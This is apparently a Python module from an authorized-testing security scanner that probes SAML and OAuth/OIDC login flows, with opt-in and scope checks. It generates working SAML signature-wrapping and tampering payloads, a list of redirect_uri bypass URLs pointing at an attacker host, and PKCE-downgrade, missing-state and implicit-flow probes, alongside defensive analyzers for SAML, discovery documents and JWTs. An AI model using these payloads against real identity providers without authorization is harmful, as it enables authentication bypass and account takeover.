"""SAML signature-wrapping / tampering probes and OAuth/OIDC flow-abuse probes.

Oracles are deliberately strict (the legacy packs treated any 200/302 as
"accepted", producing false positives):

* SAML: a variant is a candidate only when the ACS response indicates an
  authenticated session (session cookie and/or authenticated-page markers)
  without a signature/validation error. A bare 200 on a login/error page is
  inconclusive, not vulnerable.
* OAuth authorize: a candidate only when the ``Location`` header proves the
  forged parameter was honored (``code=`` returned despite missing/plain
  PKCE or missing state, ``access_token=`` in the implicit-flow fragment,
  or a redirect to the attacker ``redirect_uri``). Login pages are
  inconclusive (no authenticated session to complete the flow).

All network probes are explicit/opt-in (``authorized=True``) and
scope-checked via ``ProgramScope`` when a db is bound.
"""
from __future__ import annotations

import base64
import hashlib
import json
import re
import time
import urllib.parse
import xml.etree.ElementTree as ET
from dataclasses import dataclass, field
from datetime import UTC, datetime
from typing import Any

import httpx

from scanner.core.db import Database
from scanner.core.scope import ProgramScope

__all__ = [
    "REDIRECT_URI_VARIANTS",
    "OAuthProbeEngine",
    "SamlProbeEngine",
    "analyze_id_token",
    "analyze_saml_response",
    "build_saml_variants",
    "verify_id_token_rs256",
]

_SAML_NS = {
    "samlp": "urn:oasis:names:tc:SAML:2.0:protocol",
    "saml": "urn:oasis:names:tc:SAML:2.0:assertion",
    "ds": "http://www.w3.org/2000/09/xmldsig#",
}

_ASSERTION_RE_BY_PREFIX = [
    re.compile(r"<(?:\w+:)?Assertion\b.*?</(?:\w+:)?Assertion>", re.DOTALL),
]
_SIGNATURE_RE = re.compile(r"<(?:\w+:)?Signature\b.*?</(?:\w+:)?Signature>", re.DOTALL)
_NAMEID_RE = re.compile(r"(<(?:\w+:)?NameID[^>]*>)(.*?)(</(?:\w+:)?NameID>)", re.DOTALL)
_AUDIENCE_RE = re.compile(r"(<(?:\w+:)?Audience>)(.*?)(</(?:\w+:)?Audience>)", re.DOTALL)
_ISSUER_RE = re.compile(r"<(?:\w+:)?Issuer[^>]*>(.*?)</(?:\w+:)?Issuer>", re.DOTALL)
_RECIPIENT_RE = re.compile(r'Recipient="([^"]*)"')
_NOT_ON_OR_AFTER_RE = re.compile(r'NotOnOrAfter="([^"]*)"')
_OBJECT_RE = re.compile(r"<(?:\w+:)?Object\b.*?</(?:\w+:)?Object>", re.DOTALL)


def _in_scope(scope: ProgramScope, url: str) -> bool:
    """ProgramScope matches hosts; empty rule sets allow (guard pattern
    shared with CsrfEngine._guard)."""
    host = (urllib.parse.urlparse(url).hostname or "").lower()
    if not host:
        return False
    if not getattr(scope, "rules", None):
        return True
    return scope.is_in_scope(host)


def _now() -> datetime:
    return datetime.now(UTC)


def _parse_ts(value: str | None) -> datetime | None:
    if not value:
        return None
    try:
        return datetime.fromisoformat(value)
    except ValueError:
        return None


def _localname(tag: str) -> str:
    return tag.rsplit("}", 1)[-1]


def analyze_saml_response(xml: str) -> dict:
    """Static analysis of a SAMLResponse document.

    Flags the preconditions for signature wrapping (multiple assertions,
    only some covered by a ds:Reference), unsigned assertions, expired
    conditions, and missing audience/recipient restrictions.
    """
    out: dict[str, Any] = {"assertions": [], "findings": [], "signed_refs": []}
    try:
        root = ET.fromstring(xml)
    except ET.ParseError as exc:
        out["findings"].append({"type": "unparseable", "severity": "medium",
                                "detail": f"XML parse error: {exc}"})
        return out
    for ref in root.iter():
        if _localname(ref.tag) == "Reference" and ref.get("URI"):
            uri = ref.get("URI")
            if uri:
                out["signed_refs"].append(uri.lstrip("#"))
    signed = set(out["signed_refs"])
    assertions = [e for e in root.iter() if _localname(e.tag) == "Assertion"]
    for a in assertions:
        info: dict[str, Any] = {"id": a.get("ID"), "signed": a.get("ID") in signed}
        for el in a.iter():
            name = _localname(el.tag)
            if name == "NameID":
                info["nameid"] = el.text
            elif name == "Issuer" and "issuer" not in info:
                info["issuer"] = el.text
            elif name == "Audience":
                info.setdefault("audiences", []).append(el.text)
            elif name == "SubjectConfirmationData":
                info["recipient"] = el.get("Recipient")
                info.setdefault("scd_not_on_or_after", el.get("NotOnOrAfter"))
            elif name == "Conditions":
                info["conditions"] = {"not_before": el.get("NotBefore"),
                                      "not_on_or_after": el.get("NotOnOrAfter")}
        cond = info.get("conditions") or {}
        exp = _parse_ts(cond.get("not_on_or_after") or info.get("scd_not_on_or_after"))
        info["expired"] = bool(exp and exp < _now())
        out["assertions"].append(info)
        if not info["signed"]:
            out["findings"].append({
                "type": "unsigned_assertion", "severity": "high",
                "detail": f"Assertion {info.get('id')} ({info.get('nameid')}) is "
                          "not covered by any ds:Reference signature.",
                "assertion_id": info.get("id")})
        if info["expired"]:
            out["findings"].append({
                "type": "expired_assertion", "severity": "medium",
                "detail": f"Assertion {info.get('id')} expiry "
                          f"{info.get('conditions')} is in the past."})
        if not info.get("audiences"):
            out["findings"].append({
                "type": "missing_audience", "severity": "medium",
                "detail": f"Assertion {info.get('id')} has no AudienceRestriction."})
    if len(assertions) > 1 and any(a["signed"] for a in out["assertions"]) \
            and any(not a["signed"] for a in out["assertions"]):
        out["findings"].append({
            "type": "xsw_precondition", "severity": "critical",
            "detail": "Response carries multiple assertions and only some are "
                      "signed: classic signature-wrapping precondition."})
    if not out["signed_refs"]:
        out["findings"].append({
            "type": "no_signature", "severity": "critical",
            "detail": "No ds:Reference/signature found in response."})
    return out


def _attacker_assertion(legit_xml: str, attacker_nameid: str) -> str:
    m = _ASSERTION_RE_BY_PREFIX[0].search(legit_xml)
    if not m:
        raise ValueError("no SAML Assertion found in legit response")
    template = m.group(0)
    template, _ = _NAMEID_RE.subn(rf"\g<1>{attacker_nameid}\g<3>", template, count=1)
    template = re.sub(r'ID="[^"]*"', 'ID="_attacker0"', template, count=1)
    return template


def build_saml_variants(legit_xml: str,
                        attacker_nameid: str = "attacker@evil.test") -> list[dict]:
    """Build XSW/tamper variants of a captured legitimate SAMLResponse.

    String surgery (not ElementTree) so original prefixes and signature
    bytes are preserved — exactly what makes XSW variants dangerous.
    """
    m = _ASSERTION_RE_BY_PREFIX[0].search(legit_xml)
    if not m:
        raise ValueError("no SAML Assertion found in legit response")
    legit_assertion = m.group(0)
    attacker = _attacker_assertion(legit_xml, attacker_nameid)
    variants: list[dict] = []

    # XSW1: legit (signed) assertion hidden in ds:Object, attacker assertion
    # presented as the response assertion. Vulnerable SPs validate the
    # signature over the hidden assertion but read the visible one.
    xsw1 = legit_xml.replace(
        legit_assertion,
        "<ds:Object>" + legit_assertion + "</ds:Object>" + attacker, 1)
    variants.append({"name": "xsw1_legit_in_object", "xml": xsw1,
                     "kind": "signature_wrapping"})

    # XSW2: attacker assertion hidden in ds:Object, legit assertion kept.
    xsw2 = legit_xml.replace(
        legit_assertion,
        legit_assertion + "<ds:Object>" + attacker + "</ds:Object>", 1)
    variants.append({"name": "xsw2_attacker_in_object", "xml": xsw2,
                     "kind": "signature_wrapping"})

    # Signature exclusion: attacker assertion, response signature stripped.
    stripped = _SIGNATURE_RE.sub("", legit_xml, count=1)
    stripped = stripped.replace(legit_assertion, attacker, 1)
    variants.append({"name": "signature_exclusion", "xml": stripped,
                     "kind": "signature_exclusion"})

    # NameID tamper: change identity, keep (now invalid) signature.
    tampered, n = _NAMEID_RE.subn(rf"\g<1>{attacker_nameid}\g<3>", legit_xml, count=1)
    if n:
        variants.append({"name": "nameid_tamper", "xml": tampered,
                         "kind": "tampering"})

    # Comment injection: split the NameID domain with an XML comment; some
    # libraries strip comments before identity mapping (confusion bugs).
    def _comment(nameid: str) -> str:
        local, _, domain = nameid.partition("@")
        return f"{local}<!---->@{domain}" if domain else f"{nameid}<!--x-->"

    commented, n = _NAMEID_RE.subn(
        lambda mm: mm.group(1) + _comment(mm.group(2).strip()) + mm.group(3),
        legit_xml, count=1)
    if n:
        variants.append({"name": "comment_injection", "xml": commented,
                         "kind": "comment_injection"})

    # Audience tamper: point the assertion at an attacker service provider.
    aud, n = _AUDIENCE_RE.subn(r"\g<1>https://attacker.example.test/sp\g<3>",
                               legit_xml, count=1)
    if n:
        variants.append({"name": "audience_tamper", "xml": aud,
                         "kind": "tampering"})

    # Expiry extension: push NotOnOrAfter five years out.
    def _extend(mm: re.Match) -> str:
        ts = _parse_ts(mm.group(1))
        if not ts:
            return mm.group(0)
        try:
            extended = ts.replace(year=ts.year + 5)
        except ValueError:
            return mm.group(0)
        return f'NotOnOrAfter="{extended.astimezone(UTC).strftime("%Y-%m-%dT%H:%M:%SZ")}"'

    extended, n = _NOT_ON_OR_AFTER_RE.subn(_extend, legit_xml)
    if n:
        variants.append({"name": "expiry_extension", "xml": extended,
                         "kind": "tampering"})
    return variants


_AUTH_MARKERS = ("logout", "sign out", "welcome", "dashboard", "my account")
_ERROR_MARKERS = ("invalid signature", "signature validation failed",
                  "assertion is not signed", "unverified", "saml validation error",
                  "invalid assertion", "authentication failed")


def _looks_authenticated(resp: httpx.Response) -> tuple[bool, list[str]]:
    reasons: list[str] = []
    set_cookie = resp.headers.get("set-cookie", "")
    if re.search(r"(session|auth|token|sso|saml)[^=;]*=", set_cookie, re.IGNORECASE):
        reasons.append("session cookie issued")
    body = (resp.text or "").lower()
    for marker in _AUTH_MARKERS:
        if marker in body:
            reasons.append(f"authenticated marker: {marker}")
            break
    return bool(reasons), reasons


@dataclass
class SamlProbeEngine:
    db: Database | None = None
    program_id: int = 0
    transport: httpx.AsyncBaseTransport | None = None
    scope: ProgramScope = field(default_factory=ProgramScope)

    @classmethod
    def for_program(cls, db: Database, program_id: int,
                    cfg: dict | None = None,
                    transport: httpx.AsyncBaseTransport | None = None) -> SamlProbeEngine:
        return cls(db=db, program_id=program_id, transport=transport,
                   scope=ProgramScope.from_rules(db.list_scope_rules(program_id)))

    def _client(self, client: httpx.AsyncClient | None) -> httpx.AsyncClient:
        if client is not None:
            return client
        return httpx.AsyncClient(transport=self.transport, follow_redirects=False,
                                 timeout=15.0)

    async def probe_variants(self, acs_url: str, legit: str,
                             attacker_nameid: str = "attacker@evil.test",
                             authorized: bool = False,
                             client: httpx.AsyncClient | None = None) -> dict:
        """Send XSW/tamper variants to an ACS endpoint. Opt-in only."""
        if not authorized:
            return {"status": "skipped", "reason": "authorized=False",
                    "results": []}
        if self.db is not None and not _in_scope(self.scope, acs_url):
            return {"status": "skipped", "reason": f"out of scope: {acs_url}",
                    "results": []}
        xml = self._coerce_xml(legit)
        if xml is None:
            return {"status": "skipped", "reason": "unparseable legit SAMLResponse",
                    "results": []}
        variants = build_saml_variants(xml, attacker_nameid)
        own = client is None
        http = self._client(client)
        results: list[dict] = []
        try:
            for v in variants:
                payload_b64 = base64.b64encode(v["xml"].encode()).decode()
                try:
                    resp = await http.post(
                        acs_url, data={"SAMLResponse": payload_b64})
                except httpx.HTTPError as exc:
                    results.append({"variant": v["name"], "kind": v["kind"],
                                    "status": "error", "candidate": False,
                                    "reason": str(exc)[:200]})
                    continue
                body_low = (resp.text or "").lower()
                error_hit = any(mk in body_low for mk in _ERROR_MARKERS)
                authed, reasons = _looks_authenticated(resp)
                accepted = (resp.status_code in (200, 301, 302, 303)
                            and authed and not error_hit)
                results.append({
                    "variant": v["name"], "kind": v["kind"],
                    "http_status": resp.status_code,
                    "accepted": accepted, "candidate": accepted,
                    "reason": "; ".join(reasons) if accepted else
                              ("validation error in response" if error_hit
                               else "no authenticated-session signal"),
                    "location": resp.headers.get("location", "")[:300],
                })
        finally:
            if own:
                await http.aclose()
        return {"status": "completed", "acs_url": acs_url,
                "results": results,
                "candidates": [r for r in results if r["candidate"]]}

    @staticmethod
    def _coerce_xml(legit: str) -> str | None:
        text = (legit or "").strip()
        if text.startswith("<"):
            return text
        try:
            decoded = base64.b64decode(text, validate=False).decode("utf-8")
        except Exception:
            return None
        return decoded if decoded.lstrip().startswith("<") else None

    def promote_candidates(self, probe: dict) -> dict:
        """Persist findings for confirmed SAML candidates."""
        promoted: list[dict] = []
        if not self.db or probe.get("status") != "completed":
            return {"promoted": promoted, "count": 0}
        for r in probe.get("candidates") or []:
            blob = json.dumps({"acs_url": probe.get("acs_url"), **r}, default=str)
            evidence_id = self.db.create_evidence(
                self.program_id, "saml-probe",
                f"saml/{r['variant']}.json",
                hashlib.sha256(blob.encode()).hexdigest(), len(blob),
                mime="application/json",
                metadata={"variant": r["variant"], "kind": r["kind"]})
            fid = self.db.create_finding_from_candidate(self.program_id, {
                "title": f"SAML {r['variant'].replace('_', ' ').title()} accepted at {probe.get('acs_url')}",
                "class": "saml_signature_wrapping" if r["kind"] == "signature_wrapping"
                         else "saml_tampering",
                "severity": "critical" if r["kind"] == "signature_wrapping" else "high",
                "confidence": "high",
                "location": probe.get("acs_url") or "",
            }, evidence_id=str(evidence_id))
            promoted.append({"variant": r["variant"], "finding_id": fid})
        return {"promoted": promoted, "count": len(promoted)}


# ---------------------------------------------------------------- OAuth --

REDIRECT_URI_VARIANTS = [
    "https://evil.example.test/callback",
    "https://victim.example.test@evil.example.test/callback",
    "https://evil.example.test#@victim.example.test/callback",
    "https://sub.victim.example.test.evil.example.test/callback",
    "https://victim.example.test.evil.example.test/callback",
    "https://victim.example.test%09@evil.example.test/callback",
    "//evil.example.test/callback",
    "https://victim.example.test/../callback",
]

_IMPLICIT_RESPONSE_TYPES = {"token", "id_token", "id_token token",
                            "code token", "code id_token", "code id_token token"}


def analyze_discovery(config: dict) -> list[dict]:
    """Config-level OIDC/OAuth weaknesses from a discovery document."""
    findings: list[dict] = []
    if not config:
        return findings
    rts = set(config.get("response_types_supported") or [])
    implicit = sorted(rts & _IMPLICIT_RESPONSE_TYPES)
    if implicit:
        findings.append({
            "type": "implicit_flow_supported", "severity": "medium",
            "detail": f"Implicit/hybrid response types enabled: {implicit}. "
                      "Tokens leak via fragments/logs/history.",
            "cwe": "359"})
    methods = set(config.get("code_challenge_methods_supported") or [])
    if methods and "S256" not in methods:
        findings.append({
            "type": "pkce_plain_only", "severity": "medium",
            "detail": f"PKCE methods advertised {sorted(methods)} without S256; "
                      "plain challenge is interceptable.",
            "cwe": "327"})
    if not methods and config.get("authorization_endpoint"):
        findings.append({
            "type": "pkce_not_advertised", "severity": "low",
            "detail": "Discovery document advertises no code_challenge_methods_supported.",
            "cwe": "327"})
    auth_methods = set(config.get("token_endpoint_auth_methods_supported") or [])
    if "none" in auth_methods:
        findings.append({
            "type": "public_client_auth", "severity": "medium",
            "detail": "token_endpoint_auth_methods_supported includes 'none' "
                      "(unauthenticated token requests). Acceptable only for "
                      "public clients with PKCE enforced.",
            "cwe": "287"})
    grants = set(config.get("grant_types_supported") or [])
    if "password" in grants:
        findings.append({
            "type": "ropc_enabled", "severity": "medium",
            "detail": "Resource-owner password grant enabled; phishable and "
                      "bypasses MFA/PKCE.", "cwe": "287"})
    if config.get("registration_endpoint"):
        findings.append({
            "type": "open_registration", "severity": "low",
            "detail": "Dynamic client registration endpoint advertised; verify "
                      "it is authenticated.", "cwe": "212"})
    return findings


@dataclass
class OAuthProbeEngine:
    db: Database | None = None
    program_id: int = 0
    transport: httpx.AsyncBaseTransport | None = None
    scope: ProgramScope = field(default_factory=ProgramScope)

    @classmethod
    def for_program(cls, db: Database, program_id: int,
                    cfg: dict | None = None,
                    transport: httpx.AsyncBaseTransport | None = None) -> OAuthProbeEngine:
        return cls(db=db, program_id=program_id, transport=transport,
                   scope=ProgramScope.from_rules(db.list_scope_rules(program_id)))

    def _client(self, client: httpx.AsyncClient | None) -> httpx.AsyncClient:
        if client is not None:
            return client
        # Never auto-follow: the Location header IS the oracle.
        return httpx.AsyncClient(transport=self.transport, follow_redirects=False,
                                 timeout=15.0)

    async def fetch_discovery(self, issuer: str,
                              client: httpx.AsyncClient | None = None) -> dict:
        own = client is None
        http = self._client(client)
        base = issuer.rstrip("/")
        config: dict[str, Any] = {}
        try:
            for suffix in ("/.well-known/openid-configuration",
                           "/.well-known/oauth-authorization-server"):
                try:
                    resp = await http.get(base + suffix)
                except httpx.HTTPError:
                    continue
                if resp.status_code == 200:
                    try:
                        config = resp.json()
                    except ValueError:
                        config = {}
                    if config:
                        break
        finally:
            if own:
                await http.aclose()
        config["_issuer"] = issuer
        config["_findings"] = analyze_discovery(config)
        return config

    @staticmethod
    def _authorize_params(auth_endpoint: str, client_id: str,
                          redirect_uri: str, **extra: Any) -> str:
        params = {"client_id": client_id, "redirect_uri": redirect_uri,
                  "response_type": "code", "scope": "openid profile",
                  "state": "enumerator-state-1"}
        params.update({k: v for k, v in extra.items() if v is not None})
        return f"{auth_endpoint}?{urllib.parse.urlencode(params)}"

    async def probe_authorize(self, auth_endpoint: str, client_id: str,
                              registered_redirect_uri: str,
                              authorized: bool = False,
                              client: httpx.AsyncClient | None = None,
                              variants: list[str] | None = None) -> dict:
        """Flow-abuse probes whose oracle is the Location header only."""
        if not authorized:
            return {"status": "skipped", "reason": "authorized=False", "results": []}
        if self.db is not None and not _in_scope(self.scope, auth_endpoint):
            return {"status": "skipped",
                    "reason": f"out of scope: {auth_endpoint}", "results": []}
        own = client is None
        http = self._client(client)
        results: list[dict] = []

        async def _get(url: str) -> httpx.Response | None:
            try:
                return await http.get(url)
            except httpx.HTTPError:
                return None

        def _record(name: str, resp: httpx.Response | None, verdict: str,
                    reason: str, **extra: Any) -> None:
            results.append({"test": name, "verdict": verdict,
                            "candidate": verdict == "candidate",
                            "http_status": resp.status_code if resp else None,
                            "location": (resp.headers.get("location", "")[:500]
                                         if resp else ""),
                            "reason": reason, **extra})

        try:
            # 1. redirect_uri validation bypasses
            for variant in (variants or REDIRECT_URI_VARIANTS):
                url = self._authorize_params(auth_endpoint, client_id, variant)
                resp = await _get(url)
                location = resp.headers.get("location", "") if resp else ""
                if location and location.startswith(variant):
                    _record("redirect_uri_bypass", resp, "candidate",
                            "authorization server redirected to attacker "
                            "redirect_uri", redirect_uri=variant)
                elif "error" in location.lower():
                    _record("redirect_uri_bypass", resp, "negative",
                            "server returned an error redirect",
                            redirect_uri=variant)
                else:
                    _record("redirect_uri_bypass", resp, "inconclusive",
                            "no redirect to attacker URI (session required "
                            "or URI rejected)", redirect_uri=variant)

            # 2. PKCE downgrade: missing challenge / plain method.
            verifier = "enumerator-verifier-" + hashlib.sha256(
                str(time.time()).encode()).hexdigest()[:24]
            cases = [
                ("pkce_missing", {}),
                ("pkce_plain", {"code_challenge": verifier,
                                "code_challenge_method": "plain"}),
            ]
            for name, extra in cases:
                url = self._authorize_params(
                    auth_endpoint, client_id, registered_redirect_uri, **extra)
                resp = await _get(url)
                location = resp.headers.get("location", "") if resp else ""
                body = (resp.text or "").lower() if resp else ""
                if "code=" in location and "error=" not in location:
                    _record(name, resp, "candidate",
                            "authorization code issued without valid S256 PKCE")
                elif "pkce" in location.lower() or "code_challenge" in location.lower() \
                        or "pkce" in body or "code_challenge" in body:
                    _record(name, resp, "negative",
                            "server explicitly rejected/enforced PKCE")
                else:
                    _record(name, resp, "inconclusive",
                            "no code issued (login required or rejected)")

            # 3. Missing/unpredictable state.
            url = self._authorize_params(auth_endpoint, client_id,
                                         registered_redirect_uri, state=None)
            resp = await _get(url)
            location = resp.headers.get("location", "") if resp else ""
            if "code=" in location and "error=" not in location:
                _record("state_missing", resp, "candidate",
                        "authorization code issued with no state parameter")
            else:
                _record("state_missing", resp, "inconclusive",
                        "no code issued with missing state")

            # 4. Implicit flow acceptance.
            url = self._authorize_params(auth_endpoint, client_id,
                                         registered_redirect_uri,
                                         response_type="token")
            resp = await _get(url)
            location = resp.headers.get("location", "") if resp else ""
            if "access_token=" in location:
                _record("implicit_flow", resp, "candidate",
                        "access token returned in redirect fragment")
            elif "error" in location.lower() and "response_type" in location.lower():
                _record("implicit_flow", resp, "negative",
                        "implicit response_type rejected")
            else:
                _record("implicit_flow", resp, "inconclusive",
                        "no token in redirect")
        finally:
            if own:
                await http.aclose()
        return {"status": "completed", "auth_endpoint": auth_endpoint,
                "results": results,
                "candidates": [r for r in results if r["candidate"]]}

    def promote_candidates(self, probe: dict) -> dict:
        promoted: list[dict] = []
        if not self.db or probe.get("status") != "completed":
            return {"promoted": promoted, "count": 0}
        for r in probe.get("candidates") or []:
            blob = json.dumps({"auth_endpoint": probe.get("auth_endpoint"), **r},
                              default=str)
            evidence_id = self.db.create_evidence(
                self.program_id, "oauth-probe",
                f"oauth/{r['test']}.json",
                hashlib.sha256(blob.encode()).hexdigest(), len(blob),
                mime="application/json",
                metadata={"test": r["test"]})
            fid = self.db.create_finding_from_candidate(self.program_id, {
                "title": f"OAuth flaw: {r['test'].replace('_', ' ').title()} "
                         f"at {probe.get('auth_endpoint')}",
                "class": "oauth_flow_abuse",
                "severity": "high", "confidence": "high",
                "location": probe.get("auth_endpoint") or "",
            }, evidence_id=str(evidence_id))
            promoted.append({"test": r["test"], "finding_id": fid})
        return {"promoted": promoted, "count": len(promoted)}


def _b64url_decode(segment: str) -> bytes:
    return base64.urlsafe_b64decode(segment + "=" * (-len(segment) % 4))


def analyze_id_token(token: str) -> dict:
    """Static JWT (id_token) review: alg confusion, kid injection, claims."""
    out: dict[str, Any] = {"header": {}, "claims": {}, "findings": []}
    parts = (token or "").split(".")
    if len(parts) < 2:
        out["findings"].append({"type": "malformed", "severity": "medium",
                                "detail": "Not a three-part JWT."})
        return out
    try:
        header = json.loads(_b64url_decode(parts[0]))
        claims = json.loads(_b64url_decode(parts[1]))
    except Exception as exc:
        out["findings"].append({"type": "malformed", "severity": "medium",
                                "detail": f"JWT decode failed: {exc}"})
        return out
    out["header"], out["claims"] = header, claims
    alg = str(header.get("alg", "")).lower()
    if alg == "none" or len(parts) == 2 or not parts[2]:
        out["findings"].append({"type": "alg_none", "severity": "critical",
                                "detail": "id_token uses alg=none / empty signature."})
    kid = str(header.get("kid", ""))
    if kid and re.search(r"(\.\.|/|\\|'|\"|;|--)", kid):
        out["findings"].append({"type": "kid_injection", "severity": "high",
                                "detail": f"Suspicious kid header: {kid!r} "
                                          "(path traversal / SQLi style)."})
    if "jwk" in header or "jku" in header or "x5u" in header:
        out["findings"].append({"type": "embedded_key_source", "severity": "high",
                                "detail": "id_token embeds its own key source "
                                          "(jwk/jku/x5u); verifiers must pin "
                                          "trusted JWKS instead."})
    now = int(time.time())
    if "exp" not in claims:
        out["findings"].append({"type": "missing_exp", "severity": "medium",
                                "detail": "id_token has no exp claim."})
    elif isinstance(claims.get("exp"), (int, float)) and claims["exp"] < now:
        out["findings"].append({"type": "expired_token", "severity": "low",
                                "detail": "id_token is already expired."})
    for required in ("iss", "aud", "sub"):
        if required not in claims:
            out["findings"].append({"type": f"missing_{required}",
                                    "severity": "medium" if required != "sub" else "low",
                                    "detail": f"id_token missing {required} claim."})
    return out


def verify_id_token_rs256(token: str, jwk: dict) -> dict:
    """Verify an RS256 id_token against a JWKS-style RSA JWK (if
    ``cryptography`` is available). Returns an explicit verdict dict."""
    try:
        from cryptography.exceptions import InvalidSignature
        from cryptography.hazmat.primitives import hashes
        from cryptography.hazmat.primitives.asymmetric import padding, rsa
    except Exception as exc:  # pragma: no cover - env dependent
        return {"verified": None, "detail": f"cryptography unavailable: {exc}"}
    parts = (token or "").split(".")
    if len(parts) != 3:
        return {"verified": False, "detail": "malformed JWT"}
    def _int(b64: str) -> int:
        return int.from_bytes(_b64url_decode(b64), "big")
    try:
        public = rsa.RSAPublicNumbers(
            e=_int(jwk["e"]), n=_int(jwk["n"])).public_key()
        signing_input = f"{parts[0]}.{parts[1]}".encode()
        signature = _b64url_decode(parts[2])
        public.verify(signature, signing_input, padding.PKCS1v15(),
                      hashes.SHA256())
    except InvalidSignature:
        return {"verified": False, "detail": "signature does not verify"}
    except Exception as exc:
        return {"verified": None, "detail": f"verification error: {exc}"}
    return {"verified": True, "detail": "RS256 signature valid for supplied JWK"}
